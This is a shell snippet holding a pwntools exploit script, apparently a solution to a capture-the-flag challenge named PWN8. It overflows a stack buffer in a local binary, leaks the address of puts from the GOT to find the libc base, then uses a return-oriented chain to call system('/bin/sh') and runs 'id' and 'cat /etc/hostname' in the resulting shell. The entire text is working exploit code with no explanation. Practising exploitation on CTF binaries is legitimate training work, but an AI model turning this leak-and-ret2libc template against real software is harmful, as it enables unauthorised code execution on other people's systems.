cd /home/kali/ctf/PWN8
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='info')

pop_rdi  = 0x400793
ret      = 0x400509
main     = 0x40070b
puts_plt = 0x400520
puts_got = 0x601018

libc_elf  = ELF('/lib/x86_64-linux-gnu/libc.so.6')
puts_off  = libc_elf.sym['puts']
system_off = libc_elf.sym['system']
binsh_off = next(libc_elf.search(b'/bin/sh'))

io = process('./pwn')

def overflow(chain):
    io.recvuntil(b'input No.1:\n')
    io.send(b'A'*88 + p64(0x200))
    io.recvuntil(b'input No.2:\n')
    io.send(b'A'*184 + chain)

overflow(p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main))
leak = u64(io.recv(6).ljust(8, b'\x00'))
log.info('puts leak = %#x' % leak)
libc_base = leak - puts_off
log.info('libc base = %#x' % libc_base)
system = libc_base + system_off
binsh  = libc_base + binsh_off

overflow(p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system))
io.sendline(b'echo PWNED_OK; id; cat /etc/hostname')
io.interactive()
PYEOF
